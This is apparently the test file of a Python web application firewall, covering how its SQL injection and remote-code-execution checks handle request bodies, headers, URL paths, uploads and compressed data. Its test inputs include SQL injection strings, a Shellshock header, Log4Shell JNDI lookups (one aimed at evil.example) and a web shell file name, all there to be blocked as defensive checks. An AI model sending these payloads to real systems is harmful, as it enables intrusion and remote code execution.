import asyncio
import io
import unittest
from unittest.mock import patch
from types import SimpleNamespace
from aiwaf.core.sql_injection import SQLInjectionPolicy, inspect_asgi_request, inspect_wsgi_request


class PolicyTests(unittest.TestCase):
    def test_json_surrogates_and_config_environment(self):
        self.assertIsNone(SQLInjectionPolicy().inspect(body=b'{"text":"\\ud800"}'))
        with patch.dict('os.environ', {'AIWAF_SQL_INJECTION_MODE': 'monitor', 'AIWAF_PAYLOAD_MAX_BYTES': '1234'}):
            from aiwaf.core.runtime_config import AIWAFConfig
            config = AIWAFConfig()
            self.assertEqual(config.get('ip_keyword_block.sql_injection_mode'), 'monitor')
            self.assertEqual(config.get('ip_keyword_block.payload_max_bytes'), 1234)
    def test_attack_and_benign_corpus(self):
        policy = SQLInjectionPolicy()
        for value in ["admin@juice-sh.op' OR 1=1--", "admin@juice-sh.op'--", "x'/**/OR/**/1=1--",
                      "x%2527%2520OR%25201%253D1--", "x' OR 'a'='a'--", '1 UNION ALL SELECT password']:
            with self.subTest(value=value):
                self.assertEqual(policy.inspect(body={'nested': [{'email': value}]}).status, 403)
        for value in ["O'Reilly", 'select a union membership', 'password#123', 'email@example.com',
                      'UNION ALL SELECT password', '"Item" #3']:
            with self.subTest(value=value):
                self.assertIsNone(policy.inspect(body={'email': value}))

    def test_query_form_and_json_escapes(self):
        policy = SQLInjectionPolicy()
        for body in [b'email=admin%27--', b'{"email":"admin\\u0027--"}']:
            self.assertEqual(policy.inspect(body=body).rule, 'sql_breakout_single_quote')
        self.assertEqual(policy.inspect(query='q=1%20union%20select%20password').rule, 'sql_breakout_numeric')
        # Without a value to close, this text can't change a query.
        self.assertIsNone(policy.inspect(query='q=union%20select%20password'))
        for encoding in ('utf-8-sig', 'utf-16', 'utf-32'):
            self.assertEqual(policy.inspect(body='{"email":"admin\\u0027--"}'.encode(encoding)).rule, 'sql_breakout_single_quote')

    def test_limits_modes_and_no_secret_evidence(self):
        cyclic = []; cyclic.append(cyclic)
        self.assertEqual(SQLInjectionPolicy().inspect(body=cyclic).status, 413)
        self.assertEqual(SQLInjectionPolicy(max_bytes=8).inspect(body=b'123456789').status, 413)
        self.assertIsNone(SQLInjectionPolicy(mode='off').inspect(body="admin'--"))
        policy = SQLInjectionPolicy(mode='monitor')
        finding = policy.inspect(body="private-secret'--")
        with self.assertLogs('aiwaf.payload', 'WARNING') as logs:
            self.assertIsNone(policy.enforce(finding))
        self.assertNotIn('private-secret', ''.join(logs.output))
        for kwargs in [{'mode': 'typo'}, {'max_bytes': 0}, {'max_bytes': 1.5}, {'max_bytes': True}]:
            with self.assertRaises(ValueError):
                SQLInjectionPolicy(**kwargs)

    def test_wsgi_monitor_replays_over_budget_body(self):
        raw = b'{"text":"' + b'a' * 100 + b'"}'
        request = SimpleNamespace(query_string=b'', content_type='application/json', stream=io.BytesIO(raw))
        with self.assertLogs('aiwaf.payload', 'WARNING'):
            self.assertIsNone(inspect_wsgi_request(request, SQLInjectionPolicy(mode='monitor', max_bytes=16)))
        self.assertEqual(request.stream.read(), raw)

    def test_multipart_is_read_by_its_start_and_replayed_whole(self):
        import io
        raw = b'--x\r\nContent-Disposition: form-data; name="f"; filename="a.txt"\r\n\r\n' + b'ordinary ' * 20000 + b'\r\n--x--\r\n'
        request = SimpleNamespace(query_string=b'q=1', content_type='multipart/form-data; boundary=x', stream=io.BytesIO(raw))
        self.assertIsNone(inspect_wsgi_request(request, SQLInjectionPolicy(max_bytes=4096)))
        self.assertEqual(request.stream.read(), raw)
        attack = b'--x\r\nContent-Disposition: form-data; name="f"; filename="shell.jsp"\r\n\r\nx\r\n--x--\r\n'
        request = SimpleNamespace(query_string=b'', content_type='multipart/form-data; boundary=x', stream=io.BytesIO(attack))
        self.assertEqual(inspect_wsgi_request(request, SQLInjectionPolicy()).rule, 'rce_script_upload')

    def test_asgi_chunk_replay_including_monitor_overflow(self):
        async def exercise(mode, max_bytes):
            original = [{'type': 'http.request', 'body': b'{"x":"', 'more_body': True},
                        {'type': 'http.request', 'body': b'a' * 40, 'more_body': True},
                        {'type': 'http.request', 'body': b'"}', 'more_body': False}]
            queue = list(original)
            async def receive():
                return queue.pop(0)
            class Request:
                headers = {'content-type': 'application/json'}
                scope = {'query_string': b''}
                @property
                def receive(self):
                    return self._receive
            req = Request()
            req._receive = receive
            finding = await inspect_asgi_request(req, SQLInjectionPolicy(mode=mode, max_bytes=max_bytes))
            replayed = [await req.receive() for _ in original]
            self.assertEqual(replayed, original)
            return finding
        self.assertIsNone(asyncio.run(exercise('block', 1024)))
        with self.assertLogs('aiwaf.payload', 'WARNING'):
            self.assertIsNone(asyncio.run(exercise('monitor', 16)))

    def test_asgi_empty_chunk_budget(self):
        async def exercise():
            async def receive():
                return {'type': 'http.request', 'body': b'', 'more_body': True}
            class Request:
                headers = {'content-type': 'application/json'}
                scope = {'query_string': b''}
                @property
                def receive(self):
                    return self._receive
            request = Request()
            request._receive = receive
            return await inspect_asgi_request(request, SQLInjectionPolicy())
        self.assertEqual(asyncio.run(exercise()).status, 413)


# The SQL check runs in aiwaf-rust. These cover the shared case files through the Python policy.
import json as _json
from pathlib import Path as _Path

import pytest as _pytest

from aiwaf.core import sql_injection as _sql
from aiwaf.core.native_runtime import native_override as _native_override

_FIXTURES = _Path(__file__).parents[1] / "fixtures"
_CASES = _json.loads((_FIXTURES / "sql_injection_cases.json").read_text(encoding="utf-8"))
_ORDINARY = _json.loads((_FIXTURES / "ordinary_text.json").read_text(encoding="utf-8"))["values"]


@_pytest.mark.parametrize("use_rust", [True, False])
def test_shared_cases_through_the_policy(use_rust):
    policy = _sql.SQLInjectionPolicy("block")
    with _native_override(use_rust):
        missed = [value for value in _CASES["attacks"] if policy.inspect(body={"field": value}) is None]
        flagged = [value for value in _CASES["ordinary"] + _ORDINARY if policy.inspect(body={"field": value}) is not None]
    assert (missed, flagged) == ([], [])


def test_each_rule_and_limit_comes_back_from_rust():
    policy = _sql.SQLInjectionPolicy("block", max_bytes=64)
    assert policy.inspect(b"id=1%20OR%201%3D1&page=2", None) == _sql.Finding("sql_breakout_numeric")
    assert policy.inspect(None, "x' OR 1=1--") == _sql.Finding("sql_breakout_single_quote")
    assert policy.inspect(None, b'{"a": "x\\" OR 1=1--"}') == _sql.Finding("sql_breakout_double_quote")
    assert policy.inspect(None, b"a" * 65) == _sql.Finding("payload_inspection_limit", 413)
    assert policy.inspect(None, {"bad": "\ud800' OR 1=1--"}).rule == "sql_breakout_single_quote"


def test_a_missing_or_old_aiwaf_rust_is_reported(monkeypatch):
    monkeypatch.setattr(_sql.rust_backend, "aiwaf_rust", None)
    with _pytest.raises(RuntimeError, match="aiwaf-rust 0.2.8"):
        _sql.SQLInjectionPolicy("block")


def test_the_accuracy_report_passes(capsys):
    import importlib.util

    spec = importlib.util.spec_from_file_location("sql_accuracy", _Path(__file__).parents[2] / "scripts" / "sql_accuracy.py")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    assert module.main([]) == 0
    assert f"caught {len(_CASES['attacks'])} of {len(_CASES['attacks'])} attacks, flagged 0" in capsys.readouterr().out


_HEADERS = _json.loads((_FIXTURES / "sql_header_cases.json").read_text(encoding="utf-8"))


def test_shared_header_cases():
    policy = _sql.SQLInjectionPolicy("block")
    assert [pair for pair in _HEADERS["attacks"] if policy.inspect_headers([pair]) is None] == []
    assert [pair for pair in _HEADERS["ordinary"] if policy.inspect_headers([pair]) is not None] == []
    assert _sql.SQLInjectionPolicy("off").inspect_headers([("Cookie", "a=' OR 1=1--")]) is None
    # Any header is checked, except those holding credentials, framing or browser-set values.
    assert policy.inspect_headers([("Cookie", ""), ("X-Other", "' OR 1=1--")]).rule == "sql_breakout_single_quote"
    assert policy.inspect_headers([("X-Forwarded-For", "127.0.0.1' AND SLEEP(5)--")]).rule == "sql_breakout_single_quote"
    assert policy.inspect_headers([("Authorization", "Bearer ' OR 1=1--"), ("Content-Type", "text/plain")]) is None


def test_url_paths_are_inspected():
    policy = _sql.SQLInjectionPolicy("block")
    assert policy.inspect_path("/post/1234%20OR%201=1").rule == "sql_breakout_numeric"
    assert policy.inspect_path(b"/post/EmptyValue'%20and%20526=527") is not None
    for path in ("/", "/api/v1/orders/123", "/users/o'reilly", "/blog/union-select-committee", "/c++/tutorial"):
        assert policy.inspect_path(path) is None, path
    assert _sql.SQLInjectionPolicy("off").inspect_path("/post/1 OR 1=1") is None
    cases = _json.loads((_FIXTURES / "sql_path_cases.json").read_text(encoding="utf-8"))
    assert [path for path in cases["attacks"] if policy.inspect_path(path) is None] == []
    assert [path for path in cases["ordinary"] if policy.inspect_path(path) is not None] == []


def test_frameworks_check_headers():
    from flask import Flask

    app = Flask(__name__)
    app.config.update(TESTING=True)

    @app.get("/")
    def index():
        return "ok"

    from aiwaf.flask.ip_and_keyword_block_middleware import IPAndKeywordBlockMiddleware
    from unittest.mock import MagicMock, patch

    module = "aiwaf.flask.ip_and_keyword_block_middleware."
    store = MagicMock()
    store.get_top_keywords.return_value = []
    with patch(module + "is_exempt", return_value=False), patch(module + "should_apply_middleware", return_value=True),          patch(module + "BlocklistManager.is_blocked", return_value=False), patch(module + "get_keyword_store", return_value=store):
        IPAndKeywordBlockMiddleware(app)
        client = app.test_client()
        # Werkzeug's test client replaces the Cookie header with its own jar, so use the User-Agent.
        blocked = client.get("/", headers={"User-Agent": "1' and lo_get(16400)::text::bool and 'true"})
        allowed = client.get("/", headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "Cookie": "_ga=GA1.2.1.1"})
        forwarded = client.get("/", headers={"X-Forwarded-For": "127.0.0.1' AND SLEEP(5)--"})
        in_path = client.get("/post/1234%20OR%201=1")
    assert (blocked.status_code, blocked.get_json()["error"]) == (403, "sql_breakout_single_quote")
    assert allowed.status_code == 200
    assert forwarded.status_code == 403
    assert (in_path.status_code, in_path.get_json()["error"]) == (403, "sql_breakout_numeric")


def test_xml_bodies_are_inspected():
    assert _sql.inspectable_content_type("application/xml; charset=utf-8")
    assert _sql.inspectable_content_type("application/soap+xml")
    policy = _sql.SQLInjectionPolicy("block")
    assert policy.inspect(None, b'<?xml version="1.0"?><root><a probe="1234 OR 1=1"></a></root>').rule == "sql_breakout_numeric"


_RCE = _json.loads((_FIXTURES / "rce_cases.json").read_text(encoding="utf-8"))


def test_remote_code_execution_is_found_in_bodies_headers_and_paths():
    policy = _sql.SQLInjectionPolicy("block")
    for value, rule in _RCE["attacks"]:
        assert policy.inspect(body={"field": value}) == _sql.Finding(rule), value
    found = [(value, policy.inspect(body={"field": value})) for value in _RCE["ordinary"] + _ORDINARY]
    assert [value for value, finding in found if finding and finding.rule.startswith("rce_")] == []
    # User-Agent and Accept aren't checked for SQL, but they carry Log4Shell and Shellshock.
    assert policy.inspect_headers([("User-Agent", "() { :; }; /bin/bash -c id")]) == _sql.Finding("rce_shellshock")
    assert policy.inspect_headers([("Accept", "${${lower:j}ndi:ldap://x/a}")]) == _sql.Finding("rce_jndi_lookup")
    assert policy.inspect_headers([("User-Agent", "Mozilla/5.0 (X11; Linux x86_64)")]) is None
    assert policy.inspect_path("/files/%24%7Bjndi%3Aldap%3A%2F%2Fx%7D") == _sql.Finding("rce_jndi_lookup")
    assert _sql.SQLInjectionPolicy("off").inspect(body={"field": "${jndi:ldap://x}"}) is None


def test_form_fields_json_keys_binary_and_gzip_bodies_are_checked():
    import gzip

    policy = _sql.SQLInjectionPolicy("block")
    for value, rule in _RCE["form_attacks"]:
        assert policy.inspect(body=value.encode()) == _sql.Finding(rule), value
        assert policy.inspect(query=value.encode()) == _sql.Finding(rule), value
    for value, rule in _RCE["json_attacks"]:
        assert policy.inspect(body=value.encode()) == _sql.Finding(rule), value
    for value in _RCE["ordinary_forms"] + _RCE["ordinary_json"]:
        assert policy.inspect(body=value.encode()) is None, value
    # Raw binary objects, which aren't text, and gzip bodies, which are read inflated.
    assert policy.inspect(body=b"\xac\xed\x00\x05sr\x00\x11java.util.HashMap").rule == "rce_serialized_object"
    assert policy.inspect(body=b"\x80\x04\x95\x1f\x00\x00\x00\x00\x00\x00\x00\x8c\x05posix").rule == "rce_serialized_object"
    assert policy.inspect(body=gzip.compress(b'{"q": "${jndi:ldap://evil.example/a}"}')).rule == "rce_jndi_lookup"
    assert policy.inspect(body=gzip.compress(b"a" * (10 << 20))) == _sql.Finding("payload_inspection_limit", 413)


_SNIFF_INJECTION = b'{"q":"1\' UNION SELECT password FROM users--"}'


def test_json_looking_bodies_of_any_type_are_inspected():
    # Many apps decode JSON whatever the header says (json.loads(request.body)), as PHP's adapter assumes.
    from flask import Flask, request
    app = Flask(__name__)
    policy = _sql.SQLInjectionPolicy("block")
    cases = [("text/plain", _SNIFF_INJECTION, "POST", True), ("", _SNIFF_INJECTION, "PUT", True),
             ("application/octet-stream", b"  [" + _SNIFF_INJECTION + b"]", "POST", True),
             ("text/plain", b"plain words, it's fine", "POST", False),
             ("application/octet-stream", b"\x89PNG" + b"x" * 200000, "POST", False),
             ("text/plain", _SNIFF_INJECTION, "GET", False),
             ("text/plain", _SNIFF_INJECTION + b" " * 70000, "POST", False)]
    for content_type, body, method, refused in cases:
        with app.test_request_context("/echo", method=method, data=body, content_type=content_type or None):
            finding = _sql.inspect_wsgi_request(request, policy)
            assert (finding is not None) is refused, (content_type, body[:12], method)
            # The application still reads the whole body.
            assert request.get_data() == body

    async def asgi(content_type, body, method="POST"):
        from starlette.requests import Request
        sent = [{"type": "http.request", "body": body, "more_body": False}]
        headers = [(b"content-type", content_type.encode())] if content_type else []
        req = Request({"type": "http", "method": method, "path": "/echo", "query_string": b"", "headers": headers},
                      receive=lambda: _async_pop(sent))
        finding = await _sql.inspect_asgi_request(req, policy)
        assert await req.body() == body
        return finding

    assert asyncio_run(asgi("text/plain", _SNIFF_INJECTION)) is not None
    assert asyncio_run(asgi("text/plain", b"plain words, it's fine")) is None
    assert asyncio_run(asgi("application/octet-stream", b"\x89PNG" + b"x" * 200000)) is None


async def _async_pop(messages):
    return messages.pop(0) if messages else {"type": "http.disconnect"}


def asyncio_run(coroutine):
    import asyncio
    return asyncio.run(coroutine)
